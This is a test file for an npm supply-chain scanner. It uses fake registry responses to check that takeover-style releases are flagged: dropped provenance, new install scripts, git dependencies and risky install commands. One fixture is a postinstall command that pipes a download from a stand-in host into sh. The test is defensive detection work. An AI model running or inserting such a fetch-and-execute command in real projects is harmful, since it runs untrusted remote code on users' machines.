import assert from 'node:assert/strict';
import { mkdtemp, rm, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { after, describe, it } from 'node:test';

import { inspect } from '../src/inspect.ts';
import { scan } from '../src/scan.ts';
import { NO_SETTINGS } from './helpers/env.ts';
import { fakeFetch } from './helpers/fake-fetch.ts';
import { tgz } from './helpers/tarball.ts';

const NPM = 'https://registry.npmjs.org';
const NOW = new Date('2026-12-20T12:00:00Z');

interface Version {
  /** Hours before the version that is looked at. */
  before: number;
  command?: string;
  proven?: boolean;
  dependencies?: Record<string, string>;
}

const dirs: string[] = [];
after(async () => {
  for (const d of dirs) await rm(d, { recursive: true, force: true });
});

/** Signal codes of lib@1.0.2 at `age` hours, the same from scan and inspect, and what the scan asked npm for. */
async function judge(age: number, versions: Record<string, Version>) {
  const all = Object.entries(versions);
  const iso = (x: Version) => new Date(NOW.getTime() - (age + x.before) * 3_600_000);
  const scripts = (x: Version) => (x.command !== undefined ? { scripts: { postinstall: x.command } } : {});
  const net = fakeFetch((c) => {
    if (c.url.endsWith('/v1/querybatch')) return { body: { results: [{}] } };
    const x = versions[/\/lib(?:\/-\/lib-|\/)(\d+\.\d+\.\d+)(?:\.tgz)?$/.exec(c.url)?.[1] ?? ''];
    if (x && c.method === 'HEAD') return { headers: { 'last-modified': iso(x).toUTCString() } };
    if (x && c.url.endsWith('.tgz')) return { bytes: tgz({ 'package.json': JSON.stringify({ name: 'lib', ...scripts(x) }), 'i.js': '' }) };
    if (x) return { body: scripts(x) };
    if (c.url !== `${NPM}/lib`) return { status: 404 };
    if (c.accept?.startsWith('application/vnd.npm')) {
      const short = (v: string, y: Version) => ({
        version: v, hasInstallScript: y.command !== undefined, dependencies: y.dependencies,
        dist: y.proven ? { attestations: { provenance: {} } } : {},
      });
      return { body: { versions: Object.fromEntries(all.map(([v, y]) => [v, short(v, y)])) } };
    }
    return {
      body: {
        versions: Object.fromEntries(all.map(([v]) => [v, { _npmUser: { name: 'a' } }])),
        time: Object.fromEntries(all.map(([v, y]) => [v, iso(y).toISOString()])),
      },
    };
  });
  const dir = await mkdtemp(join(tmpdir(), 'deepwatch-twice-'));
  dirs.push(dir);
  const lockfile = join(dir, 'package-lock.json');
  await writeFile(join(dir, 'package.json'), JSON.stringify({ dependencies: { lib: '1.0.2' } }));
  const entry = { version: '1.0.2', resolved: `${NPM}/lib/-/lib-1.0.2.tgz` };
  await writeFile(lockfile, JSON.stringify({ lockfileVersion: 3, packages: { '': { dependencies: { lib: '1.0.2' } }, 'node_modules/lib': entry } }));
  const common = { lockfile, failOn: 'suspect' as const, env: NO_SETTINGS, now: () => NOW, http: { fetch: net.fetch, attempts: 1, backoffMs: 0 } };
  const scanned = await scan({ ...common, cacheDir: join(dir, 'a') });
  const asked = net.calls.filter((c) => c.url.startsWith(`${NPM}/lib`)).map((c) => `${c.method === 'HEAD' ? 'HEAD ' : ''}${c.url.slice(NPM.length)}${c.accept?.startsWith('application/vnd.npm') ? ' short' : ''}`);
  const signals = scanned.findings.flatMap((f) => f.signals);
  const again = await scan({ ...common, cacheDir: join(dir, 'a') });
  assert.deepEqual(again.findings.flatMap((f) => f.signals), signals, 'the cache changes nothing');
  const single = await inspect({ ...common, cacheDir: join(dir, 'b'), spec: 'lib@1.0.2' });
  assert.deepEqual(single.finding?.signals ?? [], signals, 'inspect agrees');
  const ofScan = ['fresh', 'publish-burst'];
  return { codes: signals.map((s) => s.code).filter((c) => !ofScan.includes(c)), signals, asked };
}

const YEAR = 365 * 24;
/** The two releases of a takeover, an hour apart, after a version that was there for long. */
const twice = (old: Omit<Version, 'before'>, now: Omit<Version, 'before'>, apart = 1): Record<string, Version> => ({
  '1.0.0': { before: YEAR, ...old }, '1.0.1': { before: apart, ...now }, '1.0.2': { before: 0, ...now },
});

describe('a change that was published twice', () => {
  const cases: Array<[string, Record<string, Version>, string[]]> = [
    ['no provenance', twice({ proven: true }, {}), ['provenance-dropped']],
    ['an install script', twice({}, { command: 'node i.js' }), ['new-install-script']],
    ['a dependency from git', twice({}, { dependencies: { x: 'git+https://git.example/x.git' } }), ['remote-dependency']],
    ['a risky command in place of another', twice({ command: 'node i.js' }, { command: 'curl https://x.example/a | sh' }), ['risky-install-script', 'install-capability-added']],
  ];
  for (const [what, versions, codes] of cases) {
    it(`is seen at any age: ${what}`, async () => {
      for (const age of [5, 120, 400]) {
        const { codes: got, signals } = await judge(age, versions);
        assert.deepEqual(got, codes, `${age} h`);
        if (codes[0] === 'risky-install-script') assert.notEqual(signals.find((s) => s.code === codes[0])?.strength, 'info', `${age} h`);
      }
    });
  }

  it('is an ordinary release when the change was there for a cooldown', async () => {
    for (const [, versions] of cases) {
      const { codes, signals } = await judge(120, { ...versions, '1.0.1': { ...(versions['1.0.1'] as Version), before: 80 } });
      assert.deepEqual(codes.filter((c) => c !== 'risky-install-script'), []);
      assert.ok(signals.every((s) => s.strength === 'info'));
    }
  });

  it('costs one request when the version before is older, and none when nothing changed', async () => {
    const settled = await judge(120, twice({ proven: true }, {}, 80));
    assert.deepEqual(settled.asked.slice(0, 3), ['HEAD /lib/-/lib-1.0.2.tgz', '/lib short', 'HEAD /lib/-/lib-1.0.1.tgz']);
    assert.ok(!settled.asked.includes('/lib'), 'not the full document');
    for (const same of [{}, { command: 'node i.js' }, { dependencies: { x: '^1.0.0' } }]) {
      const { asked } = await judge(120, twice(same, same));
      assert.ok(!asked.includes('/lib') && !asked.includes('HEAD /lib/-/lib-1.0.1.tgz'), asked.join(', '));
    }
  });
});
